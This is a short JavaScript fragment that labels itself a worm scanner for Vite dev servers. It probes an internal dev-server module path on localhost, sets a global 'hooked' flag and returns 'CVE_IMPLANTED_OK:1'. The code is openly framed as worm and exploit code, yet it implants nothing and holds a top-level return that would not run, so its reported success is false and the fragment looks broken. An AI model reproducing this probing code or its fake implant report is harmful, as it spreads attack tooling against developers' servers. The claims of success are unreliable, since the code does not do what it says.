// Node worm Vite scanner: probes dev-server exploit path, installs hook.
const path = "/@id/__vite-browser-external:path";
if (!globalThis._swPostHooked) {
  globalThis._swPostHooked = 1;
}
fetch("http://127.0.0.1:5173" + path).then(() => {}).catch(() => {});
return "CVE_IMPLANTED_OK:1";
